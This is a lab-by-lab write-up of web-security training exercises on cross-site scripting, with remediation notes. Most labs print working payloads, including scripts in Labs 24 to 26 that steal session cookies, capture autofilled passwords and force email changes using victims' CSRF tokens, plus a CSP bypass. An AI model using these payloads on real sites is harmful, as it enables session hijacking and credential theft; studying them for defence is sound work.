# Lab 18 — DOM XSS in jQuery anchor href attribute sink using location.search source

## Objective

A DOM-based XSS exists where jQuery sets a link's `href` from a URL parameter. The goal is to call `alert`.

## Methodology

jQuery code:

```js
$(function(){
  $('#backLink').attr("href", (new URLSearchParams(window.location.search)).get('returnUrl'));
});
```

The source is `location.search` (parameter `returnUrl`), the sink is jQuery `.attr("href", ...)`, which sets the entire `href`. The payload:

```
javascript:alert(document.cookie)
```

Clicking the "Back" link executes it via the `javascript:` pseudo-protocol.

## Finding

Because the sink delivers the *entire* attribute value (it does not concatenate into the middle of markup), nothing needs to be escaped or closed, the `javascript:` URL is supplied directly. The sink's shape dictates the technique.

## Impact

Any sink that assigns a whole URL to `href`/`src` is exploitable with a scheme payload, independent of quote encoding. jQuery's `.attr` is a frequent culprit because it looks innocuous.

## Lesson Learned

Validate URL values against an allow-list of safe schemes before assigning them to link or source attributes, on the client side as well as the server.

---

# Lab 19 — DOM XSS in document.write sink using source location.search inside a select element

## Objective

A DOM-based XSS exists where `document.write` writes a URL parameter inside a `<select>` element. The goal is to call `alert`.

## Methodology

The source is `location.search`, written by `document.write` into a stock-checker `<select>`. Inside a `<select>`, the parser does not instantiate an injected active element (such as an `<img onerror>`) as a live node, so the handler is never armed. The fix is to close the `<select>` first, dropping into normal HTML context where the element is born live:

```
</select><img src=1 onerror=alert(1)>
```

## Finding

`<select>` is a special parsing context: the vector must first escape it with `</select>` before an element-plus-handler payload will execute. This is the "surrounding context" idea applied to a parser-specific container rather than an attribute or string.

## Impact

The same `<img onerror>` that fires in ordinary HTML is inert inside `<select>`, a reminder that *where* the sink writes determines whether a valid-looking payload runs at all.

## Lesson Learned

Encode input flowing into `document.write`, and be aware that parser contexts (`select`, `textarea`, `title`) neutralise child elements until the context is closed.

---

# Lab 20 — DOM XSS in jQuery selector sink using a hashchange event

## Objective

A DOM-based XSS exists where a jQuery selector is built from `location.hash` in a `hashchange` handler. The goal is to call `print()` (alert is suppressed in a cross-origin iframe).

## Methodology

Inline script:

```js
$(window).on('hashchange', function(){
  var post = $('section.blog-list h2:contains(' + decodeURIComponent(window.location.hash.slice(1)) + ')');
  if(post) post.get(0).scrollIntoView();
});
```

The source is `window.location.hash`, the sink is `$()` receiving a string built from the hash. The key insight is that jQuery's `$()` uses an internal regex that detects HTML *anywhere* in the string, if it finds `<...>`, it stops treating the input as a selector and **creates the element**. So there is no need to break out of `:contains()`. An `<img>` anywhere in the string suffices. Delivery via an exploit page that fires `hashchange` without interaction:

```html
<iframe src="https://LAB/#" onload="this.src+='%3Cimg%20src=1%20onerror=%22print()%22%3E'"></iframe>
```

The trailing `#` on the iframe `src` is essential: without it, `this.src += '<img...>'` lands in the URL path rather than the fragment, and `hashchange` never fires. The encoding works because `decodeURIComponent` reverses it.

## Finding

`$()` is a sink of element *creation* through HTML detection, not just selection. The delivery subtlety, the `#` that turns a `src` append into a `hashchange` was the mechanical blocker, separate from the conceptual vector.

## Impact

Passing untrusted data to `$()` can create DOM nodes, not just query them, making it a dangerous sink. `print()` is used because `alert` is suppressed in cross-origin iframes.

## Lesson Learned

Never build a jQuery selector from untrusted input, pass user data only as a value, never as part of the selector string. Treat `location.hash` as attacker-controlled.

---

# Lab 21 — DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded

## Objective

A DOM-based XSS exists in an AngularJS application, with angle brackets and double quotes HTML-encoded. The goal is to call `alert`.

## Methodology

Recon showed `ng-app` on the `<body>`, placing almost the whole page under Angular scope, the injection point is the search function. Inside an `ng-app` region, Angular evaluates `{{ expression }}` as code (template interpolation). The confirmation probe:

```
{{7*7}}
```

rendered `49`, confirming the region. A bare `{{alert(1)}}` does not execute: it is blocked by the AngularJS sandbox. The sandbox escape that worked:

```
{{$on.constructor('alert(1)')()}}
```

## Finding

The sandbox blocks direct access to `alert`/`window` but not the `Function` constructor. A function's `.constructor` is `Function` itself. `$on` is a scope method (a function), so `$on.constructor` is `Function`, and `Function('alert(1)')()` compiles and runs the string in the global scope, outside the sandbox. Equivalent variants include `{{constructor.constructor('alert(1)')()}}` and `{{$eval.constructor('alert(1)')()}}`.

## Impact

The vector uses no angle brackets or event handlers, so it works where the HTML context is locked down. It generalises: any template sandbox that exposes `.constructor` falls to the `Function` constructor. This anchors the broader pattern of client-side template injection that reappears in modern frameworks.

## Lesson Learned

Avoid rendering untrusted input inside template expressions. AngularJS specifically is dated, but the template-injection class: `{{7*7}}` as a probe, constructor-based sandbox escape, remains relevant to current engines.

---

# Lab 22 — Reflected DOM XSS

## Objective

A DOM-based XSS where the input makes a round-trip through the server before reaching a client-side sink. The goal is to call `alert`.

## Methodology

There was no relevant inline script, in the Network tab (Fetch/XHR filter) the search became an XHR whose JSON response body was `{"results":[],"searchTerm":"FLAG"}`, processed by `searchResults.js`. The sink is:

```js
eval('var searchResultsObj = ' + this.responseText)
```

inside the `xhr.onreadystatechange` callback. The source is `window.location.search` (appended to the request path). The input lands in `"searchTerm":"INPUT"` within the string that `eval` executes. Inside the string it is data, outside it is executable JavaScript. The server escapes `"` with `\`, so I reused the escape-the-escape trick from Lab 12:

```
\"};alert(1)//
```

`\"` defeats the server's escape and closes the JSON string (the server's backslash is consumed escaping mine, freeing the quote); `}` closes the object; `;` ends the `var` statement, `alert(1)` runs and `//` comments the leftover `"}`.

## Finding

This is a hybrid: reflected (server round-trip) plus DOM (client-side sink). The render function used `innerText`/`createElement`/`setAttribute` (all safe, a red herring) and the only dangerous sink is the `eval`. In an `eval` context, a bare `alert(1)` *does* execute (unlike `innerHTML`), because `eval` runs its argument as JavaScript.

## Impact

It combines the JavaScript-string techniques (Labs 10–13) with the escape-the-escape trick (Lab 12), now inside an `eval`. The official solution uses the balance variant (`\"-alert(1)}//`), but both resolve.

## Lesson Learned

`eval` on data derived from a response that includes user input is a severe sink. Parse JSON with `JSON.parse`, never `eval`, and never reflect unencoded input into a JSON string that will be evaluated.

---

# Lab 23 — Stored DOM XSS

## Objective

A stored DOM-based XSS in the blog comment function, where `comment.author` is stored and rendered client-side. The goal is to call `alert`.

## Methodology

Comments are loaded via an external script (`loadComments('/post/comment')`), and the response is parsed with `JSON.parse` (safe). The source is `comment.author`, the sink is:

```js
firstPElement.innerHTML = firstPElement.innerHTML + escapeHTML(comment.author);
```

The real vulnerability is a broken sanitiser:

```js
function escapeHTML(html){
  return html.replace('<','&lt;').replace('>','&gt;');
}
```

`String.replace` with a *string* argument replaces only the **first** occurrence (a global regex `/</g` would be required), so only the first `<` and first `>` are escaped, everything after passes raw. The payload:

```
</p><img src=1 onerror="alert(1)">
```

`escapeHTML` escapes the `<`/`>` of `</p>` (the first occurrences), while the `<img>` survives raw and fires `onerror`. The resulting DOM is `<p>&lt;/p&gt;<img src="1" onerror="alert(1)"> | ...`.

## Finding

The `</p>` here is not a context break, it was encoded (`&lt;/p&gt;`) and closed nothing. It acts as bait that absorbs the single escape the broken sanitiser performs, freeing the `<img>`. Any dummy tag first would do the same. A hint I nearly caught earlier: testing `<script>alert(1)</script>` turned `<script>` into text (first `<>` escaped) but made `</script>` vanish (second `<>` raw = an orphan closing tag the browser discards), that disappearance signalled the second occurrence was unescaped.

## Impact

The danger migrated from the parse step (`JSON.parse`, safe) to the `innerHTML` assignment with a broken escaper. `String.replace('x', ...)` replacing only the first occurrence is a common production bug, when you see such a sanitiser, test multiple occurrences. The second and later pass through.

## Lesson Learned

Use a vetted sanitiser or `textContent`, never a hand-rolled `replace`. Global replacement requires a regex with the `g` flag. The single-occurrence default is a silent security bug.

---

# Lab 24 — Exploiting cross-site scripting to steal cookies

## Objective

A stored XSS exists in the blog comment function, and a simulated victim views all comments. The goal is to exfiltrate the victim's session cookie and use it to impersonate them.

## Methodology

With no exploit server and no usable Burp Collaborator (Community), I used the blog itself as the return channel: the stored payload runs in the victim's browser, reads their `document.cookie`, and re-posts it as a new comment that I then read. Only the `comment` field escapes to HTML (closing `</p>`), `name` and `website` are encoded. Here the injected `<script>` *executes* (stored and parsed into the document), so no `<img onerror>` is needed. The central obstacle is CSRF: posting a comment requires a `csrf` token bound to the poster's session, so it must be extracted at runtime. The payload (comment field):

```html
</p><script>
fetch('/post?postId=2').then(r=>r.text()).then(html=>{
  var csrf = new DOMParser().parseFromString(html,'text/html').querySelector('[name=csrf]').value;
  fetch('/post/comment',{
    method:'POST',
    headers:{'Content-Type':'application/x-www-form-urlencoded'},
    body:'csrf='+csrf+'&postId=2&comment='+encodeURIComponent(document.cookie)+'&name=x&email=x@x.com&website=https://LAB/'
  })
})
</script>
```

The first `fetch` GETs the page with the victim's session (yielding *their* CSRF token), `DOMParser` extracts the token, and the second `fetch` POSTs a comment containing the victim's `document.cookie`. The comment appeared with the victim's `session` cookie (different from my own), which I swapped into my browser to take over their session.

## Finding

Reading `document.cookie` is local and needs no CSRF. Only the *posting* step requires the victim's CSRF token, extracted at runtime. Structural DOM parsing (`DOMParser` + `querySelector`) is more robust than a regex for pulling the token, since it tolerates variations in quoting, order, and whitespace.

## Impact

This is session hijacking, the concrete answer to "so what?" behind an `alert`. The solution is deliberately noisy: any visitor's cookie is exposed publicly in the comments, which advertises the attack. In a real engagement the exfiltration would go out-of-band (e.g. a DNS lookup with the cookie as a subdomain, read from the attacker's logs) to stay covert. "It worked" is not the end of the analysis, "it worked without being caught" is the real bar.

## Lesson Learned

Set `HttpOnly` on session cookies so JavaScript cannot read them, the single most effective defense against this exfiltration. Combined with output encoding, it closes the vector.

---

# Lab 25 — Exploiting cross-site scripting to capture passwords

## Objective

A stored XSS exists in the blog comment function, and the simulated victim has credentials saved in the browser's password manager. The goal is to capture the victim's username and password and log in as them.

## Methodology

 The password is not present in the DOM (the victim does not type it when reading comments), so I injected a fake login form: the victim's password manager recognises it as a login form for the origin and auto-fills the username and password into the injected fields. `type=password` is the structural trigger (the manager scans the DOM for `input[type=password]`). Autofill is asynchronous, reading the value on load would find it empty. So an `onchange` handler on the password field fires at the exact moment the manager commits the value. The payload (comment field):

```html
</p><input name=username id=username>
<input type=password name=password onchange="
  var u=document.getElementById('username').value;
  var p=this.value;
  fetch('/post?postId=2').then(r=>r.text()).then(html=>{
    var csrf=new DOMParser().parseFromString(html,'text/html').querySelector('[name=csrf]').value;
    fetch('/post/comment',{
      method:'POST',
      headers:{'Content-Type':'application/x-www-form-urlencoded'},
      body:'csrf='+csrf+'&postId=2&comment=username='+encodeURIComponent(u)+' password='+encodeURIComponent(p)+'&name=x&email=x@x.com&website='
    })
  });
">
```

The exfiltrated credentials let me log in, solving the lab.

## Finding

The inputs are HTML and must sit in the HTML of the comment, not inside `<script>` (where they would be read as JavaScript and create no DOM nodes, so no autofill). Only the `onchange` content is JavaScript. Inside the handler, `this` is the password field (`this.value` is the password), while the username field needs an `id` to be reached via `getElementById`. `encodeURIComponent` on both values is the correct decision regardless of the observed password, an arbitrary password could contain `&`/`+`/`=` that break the URL-encoded body. Robustness is judged by the worst case, even when it does not occur.

## Impact

This weaponises the password manager itself: plant a fake form and the browser writes the secret into a field the attacker controls. The in-band exfiltration is even noisier than Lab 24, because it publishes the cleartext password in a public comment, reinforcing that the covert path (out-of-band) is preferable in a real attack.

## Lesson Learned

Output encoding prevents the injected form. Users and defenders should also be aware that aggressive autofill into any matching form is a real risk, scoping autofill and encoding output together close the vector.

---

# Lab 26 — Exploiting cross-site scripting to perform CSRF

## Objective

A stored XSS exists in the blog comment function. The goal is to steal the CSRF token of whoever views the comments and use it to change the victim's email address, a state-changing action, not just exfiltration.

## Methodology

Recon (logged in as `wiener:peter`): changing my own email issued `POST /my-account/change-email` with body `email=...&csrf=...`. The injection opened in the `comment` field (closing `</p>`). I reused the Lab 24 architecture, fetch the victim's page same-origin, extract their CSRF at runtime, then POST the change:

```html
</p><script>
fetch('/my-account').then(r=>r.text()).then(html=>{
  var csrf = new DOMParser().parseFromString(html,'text/html').querySelector('[name=csrf]').value;
  fetch('/my-account/change-email',{
    method:'POST',
    headers:{'Content-Type':'application/x-www-form-urlencoded'},
    body:'email=abcd%40abcd.com&csrf='+csrf
  })
})
</script>
```

A typo (`parserFromString` instead of `parseFromString`) once stalled this: a `TypeError` inside the `.then` rejected the Promise silently (no `.catch`), so the GET "went" but the nested POST was orphaned. Testing in the browser console first (the typo shows in red immediately) and adding `.catch(e=>console.log(e))` to surface swallowed exceptions is the method lesson.

## Finding

The CSRF token is bound to the victim's **session**, not to a particular request or step order. It can be read from any page that renders the token for that session. Because the request leaves the victim's browser, their session cookie accompanies it automatically (same-origin fetch). The token is also static per session (not single-use per action), so a token read from one page suffices.

## Impact 

The application *has* a CSRF token on the change-email form: a defense meant to stop classic CSRF, yet it collapses. Every CSRF token assumes the attacker operates **cross-origin** and cannot **read** the victim's page (from `evil.com` you cannot read their `/my-account`). XSS runs **same-origin**, in the victim's browser, so it reads the token freely, breaking exactly the premise the token protects. Anti-CSRF therefore does not protect against XSS, XSS is strategically superior.

## Lesson Learned

CSRF tokens do not mitigate XSS, the Same-Origin Policy premise they rely on is void once script runs in-origin. Fixing the XSS (output encoding) is the only real remedy, defense-in-depth tokens are not a substitute.

---

# Lab 27 — Reflected XSS protected by very strict CSP, with dangling markup attack

## Objective

A reflected XSS protected by a strict CSP, in the `/my-account` email field. The goal is to change the victim's email to `hacker@evil-user.net`, exfiltrating/using the CSRF token under the CSP.

## Methodology

The reflection is a GET parameter: `/my-account?email=PAYLOAD` reflects inside the `value="..."` of the email field (the form submission itself 302-redirects and reflects nothing, a recon correction, since the same data is reachable from different points of the app). The CSP (`default-src 'self'; img-src 'self'; script-src 'self'; ...`) blocks external image loads, so a classic dangling-markup `<img src='//attacker'>` dies. But there is **no `form-action` directive**. `form-action` is a navigation directive and does not inherit from `default-src`, so with it absent, forms can submit anywhere. The solution is **form hijacking**.

The approach that converged was a direct one-stage form hijack: set the email field's `value` to the attacker's address and inject a submit button inside the original form (which already has `action=/change-email`, `method=POST`, and the CSRF token), so the victim's click posts the change with their own token adopted. Delivery is a top-level redirect, not an iframe:

```html
<script>location="https://LAB-ID/my-account?email=hacker@evil-user.net%22%3E%3Cbutton%20type=submit%3EClick%20me%3C/button%3E"</script>
```

The decisive fix was **encoding**: in an earlier form, the raw `"`, `<`, `>` in the payload closed the `location` string early, causing a JavaScript syntax error so the `<script>` never ran and the redirect never fired. URL-encoding the payload *inside* the string (`%22`, `%3C`, `%3E`, `%20`) let the script run, the bot click, and the original form post the change with the victim's CSRF, solving the lab.

## Finding

Dangling markup injection is a JavaScript-free exfiltration technique (inject an unclosed attribute like `<img src='//attacker?` that swallows everything up to the next quote on the page), useful when script is blocked. It is forward-only: it captures only what lies *ahead* of the injection point. Here the classic form has been hardened by browsers (Chrome now blocks URLs with `<`/newline to kill dangling markup), so the working path was form hijacking, which slips under a CSP focused on script and resources because `form-action` was absent.

## Impact

The one-stage form hijack always worked, the apparent failures were delivery and encoding, not the lab. The lesson is that a CSP is only as strong as its least-specified directive, a missing `form-action` opens a submission-redirect channel regardless of how strict `script-src` is.

## Lesson Learned

Specify `form-action 'self'` (and `base-uri`) explicitly in CSP, they do not inherit from `default-src`. Fix the reflection with output encoding, CSP is a secondary control with easily-overlooked gaps.

---

# Lab 28 — Reflected XSS protected by CSP, with CSP bypass

## Objective

A reflected XSS in the search function, protected by a CSP. The goal is to bypass the CSP and call `alert`. (Chrome-only, as it relies on a Chrome directive.)

## Methodology

The search reflects inside an `<h1>`, I confirmed I could escape it with `</h1>`, but an inline `<script>` does not execute because of `script-src 'self'`. The response CSP header is:

```
default-src 'self'; object-src 'none'; script-src 'self'; style-src 'self'; report-uri /csp-report?token=
```

The `token=` is empty by default and fed by the GET parameter `token`, which reflects **inside the CSP header**, at the end (`report-uri` is the last directive). CSP policy injection: adding `;` appends my own directives to the existing policy. I cannot override `script-src` by duplication (when a directive repeats, the *first* wins, and my injection is always after the original). Instead I injected `script-src-elem`: a different, more specific directive that takes precedence over `script-src` for `<script>` elements, and which the original policy lacks, so the injected one governs.

**Stage 1 (loosen the CSP):**

```
token=;script-src-elem 'unsafe-inline'
```

The single quotes in `'unsafe-inline'` are mandatory, without them the browser treats it as a hostname and silently ignores it.

**Stage 2 (deliver the XSS):**

```
search='</h1><script>alert(1)</script>
```

Full payload (decoded):

```
/?token=;script-src-elem 'unsafe-inline'&search='</h1><script>alert(1)</script>
```

The self-visit solved the lab.

## Finding

`script-src-elem` controls `<script>` elements (not inline event handlers, which fall under `script-src`/`script-src-attr`), so the freed vector is a `<script>` tag. It wins by specificity, not position, which matters because the reflected injection point (the trailing `report-uri`) is always *after* the original `script-src`, where a duplicate would lose the first-wins contest.

## Impact 

The CSP's own defensive feature (`report-uri`, built for defenders to monitor violations) became the vector that dismantles the policy: the defense reflects unsanitised input inside itself and self-sabotages. A poorly implemented security mechanism is not merely weak, it frequently *enlarges* the attack surface.

## Lesson Learned

Never build a CSP header from unsanitised user input. Encode any value reflected into a response header, and treat the policy string as a security-critical sink.

---

# General Takeaways

## Common Patterns Across Labs

Four ideas run through the entire module.

**Context dictates the vector.** The single most useful mental model is that each injection context has one "execution key": `<script>`/handler between HTML tags, breaking (or interpolating) a string in JavaScript, `${}` in a template literal, a `javascript:` scheme in a URL attribute, a dangerous sink (`innerHTML`, `document.write`, `eval`, jQuery `$()`) in the DOM. Hardening the keys of other contexts does nothing if this context's key is open: the template-literal and CSP labs are the sharpest examples.

**Delivery and execution are a second axis.** A valid payload still has to fire and reach a victim. Vectors split into auto-firing (`onload`, SMIL `onbegin`, `autofocus`), interaction-dependent (click, `accesskey`), and cross-user delivery (exploit-server redirect vs iframe, constrained by anti-frame headers). The impact labs show that the alert is a placeholder, the real outcomes are cookie theft, credential capture via the password manager, and forced state-changing actions.

**Same-origin is the strategic core.** Because injected script runs in the victim's origin, it reads what cross-origin attackers cannot: `document.cookie`, autofilled credentials, and CSRF tokens. This is why XSS defeats anti-CSRF tokens outright and why `HttpOnly` is the meaningful cookie defense.

**The parser is literal.** Most dead ends were tokenisation, not logic: an unclosed `<animate>` swallowing its sibling, a `/` consumed into an unquoted value, entities decoded at execution but not at inspection, `String.replace` touching only the first match, a `#` that turns a `src` append into a `hashchange`. Reading the parser byte by byte resolved more bugs than any payload cleverness.

## Testing Methodology

My general workflow for XSS testing:

1. Identify every point where input is reflected or stored, and which field or parameter carries it, search boxes, comment forms (including the author/website fields that become links), headers, and the URL.
2. Determine the context: for server-side reflection, read the response and locate the exact surrounding syntax (HTML text, attribute, JS string, template literal). For DOM XSS, use DevTools (Elements for HTML sinks, Sources + global search + breakpoints for execution sinks) because view-source shows only pre-JS markup.
3. Probe what is filtered or encoded, one variable at a time, with a clear oracle (a status code, a reflected flag, a rendered element).
4. Select the context's execution key and build the minimal payload that reaches it. Handle the leftover delimiter (balance vs comment) based on the syntax that follows the injection.
5. Resolve delivery: self-visit vs simulated victim, and framable vs top-level redirect depending on the target's anti-frame headers.
6. For exploitation, chain `fetch` + `DOMParser` to read same-origin secrets (CSRF tokens, page state) at runtime, and prefer out-of-band exfiltration for stealth.
7. URL-encode payloads nested inside strings or attributes to stop characters from terminating the surrounding context prematurely.

## Remediation Notes

- Apply context-aware output encoding wherever untrusted input is rendered: HTML, attributes, JavaScript strings, URLs, and even response headers each need the right encoding.
- Prefer safe DOM APIs: `textContent` over `innerHTML`, `createElement`/`setAttribute` over `document.write`, `JSON.parse` over `eval`. Never build a jQuery selector from user input.
- Validate URL schemes against an allow-list to block `javascript:` and `data:`.
- Set `HttpOnly` on session cookies and recognise that CSRF tokens do not mitigate XSS.
- Deploy a Content Security Policy as defense-in-depth, but specify every relevant directive explicitly (including `form-action` and `base-uri`, which do not inherit from `default-src`) and never reflect user input into the policy header.
- Do not rely on tag/attribute denylists: the SVG/SMIL and custom-element surfaces alone defeat them.

---

# Final Reflection

This module was a progression through injection *contexts*. The early labs hand you a permissive HTML context, the later ones wall off every obvious key and force you to find the one construct the application forgot, a custom element's inherited handlers, a SMIL animation that writes an attribute, a template literal's interpolation, a CSP directive reflected into its own header. Once the "context dictates the vector" model is internalised, the apparent jump in difficulty collapses into a single question asked in different syntax: what is this context's execution key, and which of its characters survive the filter?

The most transferable insight is that the `alert` is never the point. Same-origin execution is what makes XSS matter: it reads cookies, harvests autofilled credentials, and lifts CSRF tokens, dissolving defenses that assume a cross-origin attacker. Thinking about *delivery* and *stealth*, not just execution, is what separates a lab solve from a real attack.

The other lasting lesson is practical: the parser and the encoding layer caused more dead ends than the injection ideas. A swallowed sibling, a consumed solidus, an entity decoded only at execution, a replace that touched one character. Learning to read the browser literally, and to encode payloads so they survive the surrounding context, was as valuable as learning the vectors themselves.
